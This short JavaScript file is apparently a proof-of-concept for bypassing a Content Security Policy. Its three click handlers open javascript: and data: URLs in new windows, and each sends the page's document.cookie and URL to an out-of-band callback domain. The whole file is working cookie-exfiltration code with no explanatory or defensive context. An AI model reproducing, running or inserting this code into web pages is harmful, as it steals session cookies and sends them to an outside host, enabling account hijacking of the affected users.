var O='https://le6l4i2c4k6eboaoqeaty8ru8grutws5f.oast.fun/';
function hit(tag){return "fetch('"+O+tag+"?c='+encodeURIComponent(document.cookie||'nocookie')+'-'+location.href)";}
document.getElementById('j').onclick=function(){try{window.open('javascript:'+hit('csp-js-noopener'),'_blank','noopener,noreferrer');document.title='clicked-js-noopener';}catch(e){document.title='err '+e}};
document.getElementById('d').onclick=function(){try{window.open('data:text/html,<script>location.href="'+O+'csp-data-noopener"<\/script>','_blank','noopener,noreferrer');document.title='clicked-data-noopener';}catch(e){document.title='err '+e}};
document.getElementById('a').onclick=function(){var a=document.createElement('a');a.href='javascript:'+hit('csp-anchor-js');a.target='_blank';a.rel='noopener noreferrer';document.body.appendChild(a);a.click();};
